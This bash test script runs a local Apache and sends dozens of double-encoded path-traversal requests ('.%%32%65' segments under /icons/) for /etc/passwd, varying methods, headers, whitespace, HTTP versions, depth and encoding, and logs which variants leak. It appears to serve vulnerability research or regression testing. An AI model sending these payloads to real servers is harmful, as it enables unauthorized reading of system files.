#!/bin/bash
set -u
DIR=test_all_leak
mkdir -p "$DIR"
. ./testlib.sh
ensure_apache

DOT7="/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd"
DOT4="/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd"
DOT11="/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd"
NODOT7="/icons/%%32%65%%32%65/%%32%65%%32%65/%%32%65%%32%65/%%32%65%%32%65/%%32%65%%32%65/%%32%65%%32%65/%%32%65%%32%65/etc/passwd"
DOT7U="/icons/.%%32%45/.%%32%45/.%%32%45/.%%32%45/.%%32%45/.%%32%45/.%%32%45/etc/passwd"
DOT7MIX="/icons/.%%32%65/.%%32%45/.%%32%65/.%%32%45/.%%32%65/.%%32%45/.%%32%65/etc/passwd"

echo "== 1. Unknown or Custom HTTP Methods (via methods Apache dispatches) =="
send_req "a1_post_no_cl"    POST "$DOT7"
send_req "a1_post_cl0"      POST "$DOT7" HTTP/1.1 $'Content-Length: 0\r\n'
send_req "a1_post_cl_body"  POST "$DOT7" HTTP/1.1 $'Content-Length: 5\r\n' "Host: localhost:$PORT" "hello"
send_req "a1_get_cl_body"   GET  "$DOT7" HTTP/1.1 $'Content-Length: 5\r\n' "Host: localhost:$PORT" "hello"

echo "== 2. Method Case Manipulation (case-insensitive headers / URL decode) =="
send_req "a2_host_lower" GET "$DOT7" HTTP/1.1 "" "" "host: localhost:$PORT"
send_req "a2_host_upper" GET "$DOT7" HTTP/1.1 "" "" "HOST: localhost:$PORT"
send_req "a2_host_mixed" GET "$DOT7" HTTP/1.1 "" "" "hOsT: localhost:$PORT"
send_req "a2_hex_upper"  GET "$DOT7U"

echo "== 3. Whitespace Abuse (tolerated in header values) =="
send_req "a3_host_dbl_space" GET "$DOT7" HTTP/1.1 "" "" "Host:  localhost:$PORT"
send_req "a3_host_tab"       GET "$DOT7" HTTP/1.1 "" "" "Host:	localhost:$PORT"
send_req "a3_conn_dbl_space" GET "$DOT7" HTTP/1.1 $'Connection:  close\r\n'

echo "== 4. HTTP Version Manipulation =="
send_req "a4_version_1_1"     GET "$DOT7" HTTP/1.1
send_req "a4_version_1_0"     GET "$DOT7" HTTP/1.0
send_req "a4_version_2_0"     GET "$DOT7" HTTP/2.0
send_req "a4_version_9_9"     GET "$DOT7" HTTP/9.9
send_req "a4_version_missing" GET "$DOT7" ""

echo "== 5. Request Target Manipulation =="
send_req "a5_depth_4"    GET "$DOT4"
send_req "a5_depth_7"    GET "$DOT7"
send_req "a5_depth_11"   GET "$DOT11"
send_req "a5_nodot"      GET "$NODOT7"
send_req "a5_hex_mixed"  GET "$DOT7MIX"
send_req "a5_query"      GET "$DOT7?x=1"
send_req "a5_empty_query" GET "$DOT7?"
curl -s -i --path-as-is "http://localhost:$PORT$DOT7#x" > "$DIR/a5_fragment.log" 2>&1
check "a5_fragment" "$DIR/a5_fragment.log"
send_req "a5_leading_dot"  GET "/./icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd"
send_req "a5_double_slash" GET "//icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd"
send_req "a5_plain_dot_tail" GET "/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/../etc/passwd"
send_req "a5_single_enc_tail" GET "/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/%2e%2e/etc/passwd"
send_req "a5_absform"    GET "$BASE$DOT7"

echo "== 6. Malformed Request Line Structure (tolerated malformations) =="
send_req "a6_semicolon_mid"    GET "/icons/.%%32%65;x/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd"
send_req "a6_post_chunked"     POST "$DOT7" HTTP/1.1 $'Transfer-Encoding: chunked\r\n' "Host: localhost:$PORT" $'0\r\n\r\n'
send_req "a6_host_tab_space"   GET "$DOT7" HTTP/1.1 "" "" "Host: localhost:$PORT	 "
send_req "a6_host_trailing_sp" GET "$DOT7" HTTP/1.1 "" "" "Host: localhost:$PORT "

finish